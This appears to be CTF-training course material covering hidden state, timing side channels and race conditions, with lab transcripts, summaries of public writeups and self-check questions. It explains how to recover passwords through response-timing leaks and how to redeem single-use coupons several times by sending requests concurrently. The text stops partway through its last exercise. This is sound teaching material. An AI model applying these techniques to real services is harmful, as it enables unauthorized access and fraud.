> You stop the lab server and start it again. Then you call `/counter`. What do you predict it prints, given it printed `hit 3` before you stopped it?
>
> > [!check]- Answer & Why  
> > Observed: the first call after a restart printed **`hit 4`**, not `hit 1`. The counter lives in a file on disk, and restarting the *program* does not touch the file. Only after I deleted `/tmp/lab_state.json` did the next call print `hit 1`. So the restart cleared the process's memory but not this state. The state was stored somewhere the restart could not reach.

The commands I used, with observed output:

```bash
kill $(cat pid); python3 lab_state.py & echo $! > pid; sleep 1
curl -s localhost:8099/counter      # observed: hit 4
rm /tmp/lab_state.json
curl -s localhost:8099/counter      # observed: hit 1
```

**Repair.** "Restart" resets only the rows of the table that live inside the restarted thing. When a challenge seems to ignore your restart, ask: *where would a restart not reach?*

---

### Procedure: the state-reset test as a field routine

| Item | Content |
| --- | --- |
| **Trigger artifact** | The same input gives different outputs, and at least one output depends on an earlier action of yours |
| **Procedure** | (1) Save a transcript of your inputs and the outputs. (2) Withhold any client-held values and repeat one input. (3) Restart the service if you own it and repeat the input. (4) If behavior differs in (2), state is client-held; if only in (3), it is in process memory; if neither changes it, suspect disk or an external store |
| **Alternatives rejected** | "Randomness" (rejected only if resetting returns a stable baseline); "bug in my client" (rejected when a clean second client reproduces the effect) |
| **Time budget (novice)** | 15 minutes |
| **Stop and re-triage if** | None of (2) or (3) changes the behavior *and* you cannot name a place where state could live. Then drop the state hypothesis and move to your next dimension (encoding, timing, or semantics) |

---

### Contrasting Cases

|  | **Case 1: picoCTF 2021 "Cookies"** | **Case 2: picoCTF 2021 "Most Cookies"** | **Case 3: lab `/counter`** | **Non-example: lab `/roll`** |
| --- | --- | --- | --- | --- |
| **Artifact** | `Cookie: name=<number>` | A Flask `session` cookie | A server file `/tmp/lab_state.json` | No stored value |
| **Where state lives** | Client side | Client side, but signed | Server disk | Nowhere |
| **Reset by withholding?** | Yes | Yes | No | Irrelevant |
| **Reset by restart?** | n/a | n/a | No | Irrelevant |
| **Replay works?** | Yes | Yes (resend the same cookie) | Not by you directly | Nothing to replay |
| **Edit works?** | Yes, change the number | Not without the secret signing key | Not from outside | n/a |

**Case 2 detail (from writeups, [Verified] via ctftime writeup 26978; not re-run by me).** The challenge's own page shows the session cookie's first segment is base64-encoded JSON. I decoded three published values myself:

```bash
echo eyJ2ZXJ5X2F1dGgiOiJzbmlja2VyZG9vZGxlIn0 | tr '_-' '/+' | base64 -d
```

Observed outputs for the three published first segments: `{"very_auth":"blank"}`, `{"very_auth":"snickerdoodle"}`, `{"very_auth":"admin"}`. The writeup reports that the cookie carries a *signature* (the remaining segments), so editing `very_auth` to `admin` requires the server's secret key, which the challenge's source reveals is drawn from a list of cookie names. I am not reproducing that step here because it is outside this unit.

**What the cases teach together.** All three stateful cases share one invariant: *the answer changes when the remembered value changes.* They differ in *how much of the memory you may touch*, which decides whether replay alone is enough or editing is also available. The non-example changes output with nothing remembered, so no reset can explain it.

---

### Faded Example

> [!question] Fill in the missing step  
> A service returns `welcome back, level 2` on request 1 and `welcome back, level 3` on request 2, using the same command both times. A teammate says "it's random." You want to test their claim in one command. **(a)** Which row of the state table do you test first, and **(b)** what single result would make you drop the state hypothesis?
>
> > [!check]- Answer & Why  
> > **(a)** Test the cheapest row first by withholding client-held values (use a fresh curl with no cookie jar), because it needs no access to the server. **(b)** If a fresh client still shows `level 2` on its *first* request and the value climbs on its *own* second request, then the memory is not in your client's cookies and you should look at server-side rows. If a fresh client shows an unrelated, patternless number, that points away from remembered state and toward randomness. The rationale is the same as the worked example: change only the state, hold the input fixed.

---

### Exit Check (Unassisted Production)

> [!question] 1. Mechanism recall  
> In your own words, what makes `/check` return `page: snickerdoodle` for one request and `page: invalid` for another, even though the URL is identical? Which two actions in the lab did you use to show it?
>
> > [!check]- Answer & Why  
> > The server's answer depends on a cookie that the client sends with the request. With the saved cookie (`-b jar`) the answer was `page: snickerdoodle`. Without it, `page: invalid`. The two actions were **replay** (send the saved cookie back) and **reset** (withhold it). Changing only that one variable and holding the URL fixed isolates the cause.

> [!question] 2. Discrimination  
> A service printed `7`, then `7`, then `9`, with the same request each time. You delete everything your client stored and the sequence is still `7`, `7`, `9` on a fresh client. What does that say about *client-held* state, and what is your next row to test?
>
> > [!check]- Answer & Why  
> > It rules out client-held state as the sole explanation, because withholding client memory did not change the sequence. Your next test is the server side: if you own the service, restart it and see whether the sequence resets (process memory). If a restart does not reset it, look for disk or an external store. **Why:** each reset targets one location, so a result that does not change under one reset narrows the remaining possibilities, which is how you reach an answer with the fewest dead ends.

> [!question] 3. Novel transfer  
> A challenge archive gives you a game's save file and a program that loads it. Loading the same file on two different days gives two different screens. Name two places *outside the save file* where hidden state might live, and one test for each.
>
> > [!check]- Answer & Why  
> > **(1)** A settings or cache file in the user's home directory. Test: run the program with a fresh, empty home directory. **(2)** Something the program reads from the system (for example a counter file or a database it opens). Test: run it in a clean, freshly created container and compare to your baseline. [Inference] A save file does not guarantee the full state; programs often read other files too. The state-reset test generalizes by asking "what is the smallest thing I can wipe to return to a baseline?"

> [!question] 4. Spiral link (ch01.it03)  
> Ch01.it03 gave three behavioral dimensions: state, timing, semantics. In the lab, which dimension explained `/counter`, and which dimension would you move to if neither withholding nor restarting changed anything?
>
> > [!check]- Answer & Why  
> > **State** explained `/counter`. If the state-reset test fails to explain the behavior and you cannot name a place where memory could live, you do not keep digging at state; you move to the next dimension on your list (timing or semantics) and test that. **Why:** the point of a hypothesis set is that a failed hypothesis moves you on after at most two dead ends.

---

### Retention Anchors

- **Primitives.** *Persistent hidden state* is memory that survives between your interactions and that you cannot see. *Replay* restores an earlier piece of that memory. The *state-reset test* wipes or withholds it and repeats one input.
- **Causal edges.** Output depends on $(\text{input}, S)$. If you change only $S$ and the output changes, $S$ matters. Each location for $S$ is cleared by a different reset, so the *reset you choose decides which location you test*.
- **Refuted misconceptions.** (1) "Output changed, so it is random" is wrong: the lab's `/counter` changed on every call yet reset to `hit 1` when I deleted its state file. (2) "Restart clears everything" is wrong: after a restart `/counter` printed `hit 4`, because the state was on disk.
- **The wrong hypothesis from this unit.** "The counter is random." Killed by the pattern (+1) plus the reset result (`hit 1` after deleting the file).
- **Honesty ledger.** **[Verified]** by my own runs: all lab outputs and the cookie decodes. **[Verified, not re-run]**: the picoCTF 2021 "Cookies" and "Most Cookies" behaviors, via public writeups only. **[Unverified]**: behavior of the lab on Debian/Kali (the commands use only the standard library and curl, so no difference is expected).
- **Next:** timing and side-channel signatures in Misc challenges (ch03.it02).

## Timing and Side-Channel Signatures in Misc Challenges

## Timing and Side-Channel Signatures in Misc Challenges

### Advance Organizer

**Goal:** when a misc challenge gives you a prompt that isn't obviously crypto, obviously a jail, or obviously an encoding puzzle, you need a way to generate a short list of candidate mechanisms and pick the cheapest test that tells them apart — landing on *this is a timing side-channel* in no more than two wrong guesses.

**One-sentence prerequisite refresher:** in ch03.01 you learned that some category-less challenges hide their real mechanism in *state* — a save file, a session, a counter that survives reconnects — and that you find this by replaying the same input twice and watching for a different answer the second time.

**When this unit's procedure applies:** the challenge is interactive (you send input, it sends a reply), replaying the same input gives the *same* answer (so it isn't state-dependent, ruling out ch03.01's mechanism), and nothing about the output content changes based on your guess — except, maybe, *how long it took to arrive*. That last clause is the whole unit.

> [!question] Entry Prediction  
> You connect to a misc service that asks for a password, one character at a time. Every wrong guess returns the identical string `Incorrect.` You send guess `a`, time it, get 0.81s. You send guess `b`, time it, get 0.92s. Naive plan: whichever guess is slower is correct, so pick `b` and move on character by character. Where does this plan fail first, and why?
>
> > [!check]- Answer & Why  
> > It fails because one measurement per candidate cannot distinguish a *real* 0.11s signal from ordinary network jitter — queueing delay, a slow DNS lookup, a garbage-collection pause on the server. A single pair of timings is a coin flip dressed up as data. The plan needs **repeated trials per candidate**, not a single shot, before you trust which one "won." You'll also need a **baseline** — a guess you already know is wrong, timed the same way — so you know what "no signal" looks like before you go hunting for "signal."

---

### Conceptual Why + Worked Example

**Why timing works at all:** most code takes a different *amount of work* depending on its input, even when it reports the same *result*. A loop that exits early on a mismatch does less work than one that runs to completion. A `sleep()` call keyed to a secret value burns wall-clock time proportional to that value. Either way, the program leaks information through a channel nobody asked it to expose: **response latency as evidence**. The skill isn't spotting that timing *can* vary — it's recognizing the recognizable shape of that variation in a live misc challenge, which is what "timing side-channel signature" means here: an interactive prompt, identical surface-level responses, and latency that moves in step with how close your guess is.

**Worked example — DamCTF 2020, `misc/side-channel`.** The challenge ships its own source, so the correct first move is **artifact-first triage**: read the code before guessing blind, the same discipline CTF08 teaches for a stripped binary (`strings`/`objdump` before you touch a debugger). The official description promises the flag is reachable without exhausting the keyspace and explicitly tells solvers the task does not require brute forcing and can be solved with a single connection — a strong hint that the *obvious* hypothesis (just brute-force the password) is a planted dead end. [ctftime](https://ctftime.org/writeup/24133)

**Dead end named:** your first instinct on seeing "password checker" might be *this is CTF01's territory — brute-force an 8-hex-digit key, ~4.3 billion combinations*. The source code kills that hypothesis directly: the password is generated from 32 random bits formatted as an eight-digit hexadecimal string, which really is too large to brute-force character-blind in a CTF timebox — but the *checking* function does something revealing. When a guessed character doesn't match, the server sleeps for a duration controlled by that character's position in the hex alphabet (0 through 15), before responding. That one line converts an intractable brute force into a 16-way timing lookup per character — 8 characters × 16 buckets, not 16⁸ combinations. The misconception corrected: *brute-force cost* and *information-per-query* are different axes; a huge keyspace with a rich side channel can be cheaper than a tiny keyspace with none. [ctftime](https://ctftime.org/writeup/24133)[ctftime](https://ctftime.org/writeup/24133)

**Baseline, then signal.** The mapping is linear and known from the source: a reply that arrives after roughly 0.3 seconds times the hex digit's position in "0123456789abcdef" identifies that digit — wrong guesses for `'0'` cost nothing, wrong guesses for `'f'` cost ~4.5s. A real solve script sends one guess per request, times the reply with a wall-clock timer around the send/receive pair, and converts elapsed time back into a digit with that same linear formula (dividing the measured time by 0.3 and indexing into the hex alphabet), repeating until the whole password is reconstructed, then submitting it on a second pass to collect the flag. [ctftime](https://ctftime.org/writeup/24133)[ctftime](https://ctftime.org/writeup/24133)

```mermaid
flowchart TD
    A[Category-less challenge: identical replies, interactive] --> B{Source available?}
    B -->|Yes| C[Artifact-first triage: read the compare/guess function]
    B -->|No| D[Blind probe: fix all but one input, vary it]
    C --> E[Hypothesis: timing side-channel signature]
    D --> E
    E --> F[Baseline trial: guess known to be maximally wrong]
    F --> G[Candidate trial, repeated N times]
    G --> H[Take median/typical latency per candidate]
    H --> I{Separation clears jitter floor?}
    I -->|No| J[Raise trial count N, or re-triage hypothesis]
    I -->|Yes| K[Accept character/bucket, extend known prefix]
    K --> G
    J --> G
```

Why this worked cheaply: the signal-to-noise ratio was enormous (0.3s steps against a local-network RTT of a few milliseconds), so even a single trial per character was decisive — that's *why* the official description could promise a one-connection solve. That generosity is the exception, not the rule, which is exactly what the faded example below corrects.

---

### Faded Example

**Scenario:** Google CTF 2020 Quals, `avr` — a login prompt on an embedded (AVR microcontroller) target reachable over the network, unrelated to any cryptographic primitive. No source is handed to you this time, only a banner and an `agent` login prompt. The service prints an `Uptime: <N>us` line before and after each login attempt. Fill in the missing steps.

**Step 1 (given):** Recognize the mechanism dimension. The responses for right/wrong password characters are visually identical (`Wrong user/password` either way), there's no save-state behavior on replay, so state dependence is ruled out — this is a **timing channel** hypothesis, same signature family as the DamCTF case, in a completely non-cryptographic, embedded-firmware context.

**Step 2 (given):** Use the `Uptime` lines themselves as the clock — subtracting the uptime reported before the attempt from the uptime reported after gives elapsed server-side microseconds, which is more precise than timing the TCP round-trip from your own machine. This is **response-latency as evidence** in its purest form: the service hands you the stopwatch.

> [!question] Step 3 — your turn: a solver measured the next-character candidate `'x'` five separate times over five fresh connections and got elapsed times of [412, 1890, 430, 445, 460] microseconds, while the median across *all* 70-ish printable-character candidates that round was 440. Is `'x'` the correct next character? What do you do with the 1890 outlier, and why repeat the trial five times at all instead of once?
>
> > [!check]- Answer & Why  
> > Take the **maximum** of the five trials for `'x'` (1890), not the mean and not the first sample — real solves of this exact challenge did precisely that, taking the maximum observed timing across five repeated trials per candidate character, then comparing each candidate's maximum against the median of all candidates to pick whichever one stood out above the pack. The outlier *is* the signal, not noise to be averaged away — a correct character triggers an extra branch of work on the server, and that extra cost shows up as a spike that jitter alone rarely produces five-for-five misses on. This is **repeated-trial averaging (informal)**: you're not computing a mean to smooth things out, you're taking enough samples that the *largest* one is very unlikely to be jitter alone, then checking whether that peak clears the rest of the field. One trial could have been the unlucky 412 or the lucky 1890 — you'd have no way to tell which.
> >
> > The practical reason for exactly five (not fifty): the real solve script ran the five trials per candidate in parallel across twenty worker processes against the full letter/digit/punctuation character set to keep wall-clock cost down — five was enough separation above the median to be reliable, and going higher would have cost solve-time for no real gain in confidence. Matching trial count to the actual noise floor you observe, rather than guessing a round number, is the judgment call. [ctftime](https://ctftime.org/writeup/23116)[ctftime](https://ctftime.org/writeup/23116)

---

### Boundary Conditions & Failure Modes

**When the signal is too small to trust at all:** an older misc writeup on a different timing-password challenge (`GoodTime`, misc 150) describes needing the response to be roughly 0.2 seconds slower than the previous best before treating it as a real hit, and still falling back to manual guessing once the string got long and queries slowed to ten seconds each. That's the honest failure mode: **as your known prefix grows, round-trip cost grows too, and the per-character signal doesn't automatically stay distinguishable from accumulated jitter.** Stop-and-re-triage condition: if three consecutive candidates all land within your established jitter floor of each other (no clear maximum), don't keep sampling the same way — widen the baseline measurement, increase trials per candidate, or reconsider whether timing is really the active dimension at all. [ctftime](https://ctftime.org/writeup/4921)

**When timing isn't the mechanism:** if a *known-good baseline* guess (one you're certain is wrong) comes back with wildly inconsistent latency run to run — swinging by hundreds of milliseconds with no structure — you're likely looking at ordinary jitter with no underlying signal, and the real mechanism is something else entirely (an encoding layer, a semantic transform) that you haven't found yet. Don't force a timing story onto noisy data; that's a second dead end you want to recognize fast, not grind through.

**Realistic timebox for a novice:** budget about 10–15 minutes to collect a handful of single-shot baseline-vs-candidate timings by hand. If a difference bigger than roughly 3–5× your observed baseline jitter doesn't show up in that window, switch immediately to a small repeated-trial script (5–10 trials per candidate) rather than continuing to eyeball raw numbers — manual timing comparison does not scale past a couple of characters.

---

### Exit Check (Unassisted Problem & Transfer)

> [!question] Unassisted Problem  
> A misc service (no source given) asks for a 6-digit numeric PIN, one digit at a time, and always replies `Access denied.` on a wrong digit. Replaying the exact same PIN attempt twice gives the same `Access denied.` both times (not a state puzzle). You time ten attempts with digit `3` in position one and get elapsed times clustered tightly around 50ms, then ten attempts with digit `7` in position one clustered tightly around 310ms, with no overlap between the two clusters. What do you conclude, and what's the very next experiment you'd run?
>
> > [!check]- Answer & Why  
> > Conclude `7` is very likely the correct first digit — a 260ms gap with zero overlap across ten trials each is far beyond ordinary jitter, the same clean-separation pattern as the DamCTF hex example. The next experiment: lock in `7` as the known prefix, then repeat the exact same ten-trials-per-candidate sweep over digits 0–9 for position two, watching for a new cluster to separate from the rest the same way. Keep re-measuring your baseline (a digit you know is wrong) at each position, since absolute latency may drift as the prefix lengthens — don't assume position one's 50ms floor still holds at position four.

> [!question] Transfer Case  
> A different retired service, Hack.lu CTF 2013's "Pay TV," doesn't make you measure wall-clock RTT at all: the server's JSON response includes two floating-point fields reporting how long the password check itself took to compute, alongside the success boolean. Does the procedure in this unit still apply, and what changes?  
> [thehackerblog](https://thehackerblog.com/pay-tv-writeup-hack-lu-ctf-2013)
>
> > [!check]- Answer & Why  
> > It still applies — **response-latency as evidence** doesn't require *you* to be the one holding the stopwatch. Here the service hands you the measurement directly as data, which actually removes your biggest noise source (network jitter) entirely, since you're reading server-reported compute time rather than inferring it from round-trip time. The hypothesis generation and repeated-trial discipline are identical; what changes is that your "trial" becomes trivially cheap and clean, so the winning character for each position is simply whichever candidate produced the largest reported compute-time value with far less need for repetition than the AVR case. The lesson: the *channel* (timing) is the hypothesis class; *how* the timing reaches you (RTT you measure vs. a field the server prints) is an implementation detail you check for before designing your experiment. [thehackerblog](https://thehackerblog.com/pay-tv-writeup-hack-lu-ctf-2013)

---

### Retention Anchors

- **Trigger:** interactive prompt, byte-identical replies across different wrong guesses, replay gives the same answer both times (rules out state) → add "timing side-channel" to your hypothesis set before anything else.
- **Invariant:** one measurement is an anecdote; a cluster of repeated trials compared against a known-wrong baseline is evidence. Never accept a single slow response as confirmation.
- **Invariant:** timing channels are not crypto-exclusive — DamCTF's was a plain misc password prompt, Google CTF's `avr` was embedded-firmware login code, neither touched a cipher.
- **Error trap:** treating keyspace size as the only cost metric. A channel that tells you one character at a time turns an intractable brute force into a cheap linear sweep — check for a side channel before you estimate brute-force time.
- **Error trap:** forgetting to re-baseline as your known prefix grows; absolute latency can drift even when the per-character signal stays real.
- **Stop-and-re-triage signal:** candidates cluster within your jitter floor with no clear outlier after a reasonable trial count — that's your cue to widen the experiment or abandon the timing hypothesis, not to keep squinting at the same numbers.

## Race Conditions and Non-Determinism as a Hypothesis

## Race Conditions and Non-Determinism as a Hypothesis

> **Provenance note (read first).** The two real artifacts in this unit are public CVEs: **CVE-2016-5195 ("Dirty COW")** and **CVE-2018-15664 (`docker cp` symlink race)**. I could not download their proofs-of-concept in this session, so I do not reproduce them. The commands and outputs below come from a tiny **original** lab server I wrote and ran for this unit. It is teaching code, not a competition artifact. Every output block is copied from what the sandbox printed. Where details of the CVEs are not asserted, I say so.

### Advance Organizer

You already own a map of dimensions for category-less challenges: representation, encoding, state, timing, semantics. This unit sits on the **state** and **timing** dimensions, where two of your earlier signatures look alike from outside:

- **Hidden state** (ch03.it01): the service remembers something between requests.
- **Timing signature** (ch03.it02): the *duration* of a response leaks information.

Now a third look-alike: the **same request gives different answers**. That can mean hidden state, true randomness, or a **race condition**. If you guess wrong, you spend the competition hammering a service with the wrong experiment.

Refresher (one sentence): in ch03.it02 you learned that response latency, averaged over repeated trials, can be evidence about what the server does internally.

**New terms, defined where they first appear:**

| Term | Plain meaning |
| --- | --- |
| **Concurrency** | Two or more requests being handled *at overlapping times*, not one after another. |
| **Thread** | One of several lines of work a program runs at the same moment. A web server usually gives each request its own thread. |
| **Race condition** | A bug where the result depends on *which thread's steps happen first* when requests overlap. |
| **Check-then-act gap** | The code first *checks* a fact ("is the coupon unused?") and later *acts* on it ("mark used"). If the world can change in between, the check is stale. The standard name is TOCTOU (time-of-check to time-of-use). |

**Timebox for a novice:** about 20 minutes for the whole discrimination below, which is three short runs. **Stop and re-triage if** sequential runs from a fresh start already differ from each other (that is neither race nor hidden state, see the table below), or if 20 minutes pass without a clean sequential transcript.

> [!question] Entry Prediction  
> A coupon page says "one use per account". You press *Redeem* once and get **OK**. A friend scripts 6 simultaneous requests on a fresh account and sometimes gets **OK three times, sometimes six, sometimes once**. Before reading on: what single extra experiment would tell you whether the server is *remembering* something or *racing*?
>
> > [!check]- Answer & Why  
> > Send the same 6 requests **one at a time** on a fresh account, twice. If the one-at-a-time transcript is identical each time and shows no anomaly (exactly one OK), the odd behavior only appears when requests *overlap*. That points to a race. If the one-at-a-time transcript itself shows the oddity, reproducibly, the server is remembering history instead. The experiment works because it removes concurrency and keeps everything else the same, so any variation that disappears was caused by concurrency.

### Intuition to Formalism (Concreteness Fading)

**Concrete: the shared whiteboard.** A shop has one whiteboard reading "Coupon: unused". Two clerks each walk up, read it, see "unused", and each hands over a discount. Only afterwards does either walk back and write "used". Neither did anything wrong *alone*. The bug is the gap between reading and writing.

**Representational: the lab server.** My lab has a `/redeem` endpoint. In `race` mode its core is:

```
if not used:        # CHECK
    sleep(GAP)      # the gap (stands in for a database round-trip)
    used = True     # ACT
    reply "OK"
else: reply "USED"
```

Timeline for two overlapping requests A and B:

| Time | Request A | Request B | `used` |
| --- | --- | --- | --- |
| t1 | checks: unused |  | False |
| t2 | (in gap) | checks: **still unused** | False |
| t3 | sets used, replies OK | (in gap) | True |
| t4 |  | sets used, replies **OK** | True |

Both got OK. Sequentially, B would start after A finished and see `used == True`.

**Abstract invariant:**

> **A race condition is present when the outcome is a function of the *interleaving* of overlapping operations, not just of the *history* of operations.** Hidden state depends on order and content of requests; a race depends additionally on *timing between them*.

```mermaid
flowchart TD
  A["Same request, different answers"] --> B["Reset to fresh start.<br/>Send N requests ONE AT A TIME.<br/>Repeat the whole run 2-3 times."]
  B --> C{"Do the runs differ<br/>from each other?"}
  C -->|"Yes"| D["Non-determinism (e.g. randomness).<br/>Not state, not race."]
  C -->|"No: identical every run"| E{"Does the transcript itself<br/>contain the oddity?"}
  E -->|"Yes, reproducibly"| F["Hidden state:<br/>output depends on history"]
  E -->|"No, looks normal"| G["Fresh start, send N requests<br/>AT THE SAME INSTANT.<br/>Repeat several trials."]
  G --> H{"Outcome differs from sequential<br/>AND varies between trials?"}
  H -->|"Yes"| I["Race condition"]
  H -->|"No"| J["Look at another dimension<br/>(encoding, semantics...)"]
```

### First-Principles Mechanism & Misconceptions

**Why the discrimination works.** Three kinds of server can all print "different answers":

1. **Hidden state:** answer = f(history). Rerun the same history from a fresh start and you get the *same* answer every time. Overlap does not matter if the server is careful.
2. **True randomness:** answer = f(history, a coin flip). Even identical fresh-start runs differ.
3. **Race:** answer = f(history, **interleaving**). One-at-a-time runs are boring and repeatable. Only overlap exposes it, and *how much* it shows changes from trial to trial because the interleaving is decided by thread scheduling, which you do not control.

**Observed evidence.** Environment: Ubuntu 24.04.5 LTS (not Debian or Kali; Kali would be equivalent here), Python 3.12.3, standard library only (`python3 lab.py <mode> <port>`; `probe.py` prints the transcripts). No package install needed. `GAP=0.0005` seconds for race mode. "Fresh instance" is my `/reset` endpoint. In a real challenge, substitute a new session, a new account, or a reconnect. If you cannot reset at all, the experiment is weaker and you should note that.

Hidden-state server (every 3rd request returns OK):

```
SEQUENTIAL, fresh instance each time:
  run1: ['USED', 'USED', 'OK', 'USED', 'USED', 'OK']
  run2: ['USED', 'USED', 'OK', 'USED', 'USED', 'OK']
  run3: ['USED', 'USED', 'OK', 'USED', 'USED', 'OK']
CONCURRENT (6 at once), fresh instance each time; count of OK per trial:
  trial1: OK x2
  trial2: OK x2
  trial3: OK x2
  trial4: OK x2
  trial5: OK x2
```

Race server (narrow 0.5 ms gap):

```
SEQUENTIAL, fresh instance each time:
  run1: ['OK', 'USED', 'USED', 'USED', 'USED', 'USED']
  run2: ['OK', 'USED', 'USED', 'USED', 'USED', 'USED']
  run3: ['OK', 'USED', 'USED', 'USED', 'USED', 'USED']
CONCURRENT (6 at once), fresh instance each time; count of OK per trial:
  trial1: OK x6
  trial2: OK x6
  trial3: OK x5
  trial4: OK x6
  trial5: OK x6
  trial6: OK x6
  trial7: OK x6
  trial8: OK x3
```

Random server (OK with probability 0.3):

```
SEQUENTIAL, fresh instance each time:
  run1: ['OK', 'USED', 'USED', 'OK', 'USED', 'USED']
  run2: ['OK', 'OK', 'USED', 'OK', 'USED', 'USED']
  run3: ['USED', 'OK', 'OK', 'OK', 'USED', 'USED']
CONCURRENT (6 at once), fresh instance each time; count of OK per trial:
  trial1: OK x1
  trial2: OK x0
  trial3: OK x0
  trial4: OK x3
  trial5: OK x0
  trial6: OK x0
  trial7: OK x3
  trial8: OK x2
```

**Reading the evidence (the decision):**

- **State server:** sequential runs identical, and the oddity (OK on every 3rd) is *in* the transcript. The concurrent count is a steady "2 of 6", the same as the sequential transcript. Overlap added nothing. Verdict: hidden state.
- **Race server:** sequential runs identical *and unremarkable* (exactly one OK, as designed). Concurrent trials give 6, 6, 5, 6, 6, 6, 6, 3. Many OKs where the rule allows one, and the number changes between trials. Verdict: race.
- **Random server:** the sequential runs already differ from each other. No need for concurrency. Verdict: non-determinism that is not state and not race.

**Alternatives rejected, and why:**

- *"Just fire 100 parallel requests and see."* On the state server this yields "2 per 6", which looks like noise and tells you nothing about *why*. You need the sequential baseline first. (This is a known-good baseline from your earlier toolkit, applied to timing.)
- *"Time each response (ch03.it02)."* My race window is 0.5 ms, below the jitter you would measure over a network. Latency would not discriminate here.

#### Misconception Refutation (Predict → Refute → Repair)

**Misconception 1: "Any inconsistent result between repeated runs is a race condition."**

> [!question] Predict  
> The *random* server gave three different sequential transcripts. Is it a race?
>
> > [!check]- Answer & Why  
> > No. Nothing overlapped. Each of those runs sent requests one at a time, so there was no interleaving to disagree about. The variation came from a coin flip. A race needs overlap as a necessary ingredient. **Repair:** before saying "race", ask whether you can make the variation vanish by removing overlap. If it persists, it is not a race.

**Misconception 2: "Race conditions only appear in binary exploitation, not misc."**

The refutation is in the real artifacts. **CVE-2016-5195 (Dirty COW)** was a race inside the Linux kernel's copy-on-write handling: one thread repeatedly tells the kernel to discard a memory page while another writes through a special file, and eventually the timing lines up. Publicly documented exploit write-ups describe the program as looping until the timing hits, which is itself the signature: *probabilistic success that improves with more attempts*. **CVE-2018-15664** (`docker cp`) is a symlink race: a path is checked, then used, and a second actor swaps the path in between. That is the same check-then-act shape as the coupon, and it is a container-escape-class bug, so it ties back to your CH06 jail work. [Unverified: the exact fixed versions of both; check the vendor advisories before citing them.]

The shape also appears in plain web services (coupons, balances, one-time tokens), which is why it shows up in misc and web challenges: *any* service that checks and then acts is a candidate.

**Wrong hypothesis to hold on the way (the failed path).** Faced with the coupon story, a tempting first hypothesis is *"hidden state: the server counts redeems per account."* Evidence that kills it: the fresh-start sequential transcript shows exactly one OK, repeatably, so history alone does not produce multiple OKs. Only overlap does. It corrects Misconception 1 in reverse: not all "weird server behavior" is state either.

**Boundary conditions.**

- A server that guards the check-and-act with a lock (my state server does) is not racy, even under concurrent load. Concurrency is necessary, not sufficient.
- If your client cannot truly overlap requests (slow loop, one connection), you will see *no* race even where one exists. A clean concurrent run is weak evidence of absence. This is why the race server above printed OK x6 almost every time: the window was wide relative to the launch spread. With a 20 ms window it printed OK x6 in all five trials, which looks deterministic but is still a race (it just stopped varying).
- Real windows are narrow. Expect many trials, and treat the *count distribution* as the data, as in repeated-trial averaging from ch03.it02.

**Detection signature (defender's view).** Duplicate "single-use" events in logs from the same account within milliseconds; a balance or counter that ends up inconsistent with the sum of its logged operations; success counts that exceed what sequential logic allows. The fix is to make check-and-act one atomic step (a lock, a database transaction with a uniqueness constraint, or a single conditional update).

### Contrasting Cases

| Case | Fresh-start sequential runs | Oddity visible sequentially? | Concurrent trials | Verdict |
| --- | --- | --- | --- | --- |
| Lab `state` server | Identical every run | **Yes** (OK on every 3rd) | Steady, 2 of 6 | Hidden state |
| Lab `race` server | Identical every run | **No** (one OK) | Varies: 6, 6, 5, 6 ... 3 | Race condition |
| Lab `random` server | **Differ** between runs | Yes, but not repeatable | Varies, but so does sequential | Non-determinism (not state, not race) |
| **Non-example:** a login that fails with "wrong password" the first time and succeeds the second, because a cookie is set | Identical every run | Yes | Same | Plain state (a session), nothing hidden by timing |
| Real: Dirty COW (CVE-2016-5195) | n/a (kernel) | n/a | Success is probabilistic, improves with repeated attempts | Race (public advisory) |

What varies across the cases is *how the variation responds to overlap*. What stays constant is the procedure: reset, sequential, compare, then overlap.

### Worked Example, then Faded Steps

**Worked (full).** Observation: "6 requests, sometimes 5 OKs, sometimes 3."

1. *Why first:* collect a baseline. Reset, send 6 one at a time, repeat 3 times. Observed: three identical transcripts, one OK each. Rationale: this rules out randomness (they match) and rules out state producing multiple OKs (history yields only one).
2. *Why second:* overlap. Reset, release 6 threads from a barrier at once, record the OK count, repeat 8 times. Observed: 6, 6, 5, 6, 6, 6, 6, 3.
3. *Decision:* the outcome differs from the baseline *and* varies between trials, so the interleaving is a cause. Race. Rejected: state (baseline contradicts), randomness (baseline matches itself).
4. *Time check:* that took three short runs. **Stop and re-triage if** your overlapped trials all equal the sequential result after 20-30 trials: your client may not be overlapping, or there is no race, and you should move to another dimension.

**Faded 1 (you do the last step).** Same baseline as above, but the *concurrent* trials print `OK x2` five times in a row, matching the sequential transcript's two OKs.

> [!question] What is the verdict, and which line of evidence rules out the race?
>
> > [!check]- Answer & Why  
> > Hidden state, which is what the lab `state` server printed. The sequential transcript already contains the oddity, repeatably, and overlap added nothing. A steady, history-predicted count under concurrency means the operations are effectively atomic, so no interleaving effect shows up.

**Faded 2 (you do the baseline too).** A service replies "token valid" or "token expired" to the same token. Describe the first experiment and the result that sends you to the concurrent step.

> [!question] What do you run first, and what must it show before you try concurrency?
>
> > [!check]- Answer & Why  
> > Run the identical request one at a time from a fresh start, at least twice, and compare transcripts. You only move to concurrency if those transcripts match each other *and* look unremarkable. If they differ, it is non-determinism (a clock, a coin flip) and concurrency is a waste of time. If they match and the oddity is already visible, it is state.

### Exit Check (Unassisted Production)

> [!question] **Mechanism recall.** In your own words, why can the same set of requests give different results only when they overlap? Name the gap that makes it possible.
>
> > [!check]- Answer & Why  
> > The server checks a fact, then later acts on it, and the fact can change in between. When two requests are both inside that gap, each sees the old value. The outcome therefore depends on scheduling order, which varies between trials. One-at-a-time requests never occupy the gap together, so they are repeatable.

> [!question] **Discrimination.** Fresh-start sequential runs: run1 `['OK','USED','OK']`, run2 `['USED','USED','OK']`. Race, state, or neither?
>
> > [!check]- Answer & Why  
> > Neither as a first conclusion: the runs differ from each other with no overlap, so it is non-determinism (like the lab `random` server). Race and state both predict *repeatable* sequential transcripts. Do not move to concurrency until this is explained.

> [!question] **Novel transfer.** A "daily spin" page lets each account spin once per day, and you suspect you can win twice. Write the three-part experiment you would run and one result that would make you drop the hypothesis.
>
> > [!check]- Answer & Why  
> > (1) Fresh account, spin once, then again sequentially; confirm the second is refused and that two fresh accounts give the same transcript. (2) Fresh account, release several spins at the same instant; repeat many trials. (3) Compare: more than one win under overlap that never happens sequentially is a race. Drop the hypothesis if, across a few dozen trials, the overlapped result always equals the sequential one, or if the sequential runs disagree with each other, since then the cause is not interleaving. Time check: about 20 minutes for a novice.

> [!question] **Spiral link.** In ch03.it01 you used a *state-reset test*. What role does it play here, and how does the ch03.it02 idea of repeated-trial averaging change when you hunt a race?
>
> > [!check]- Answer & Why  
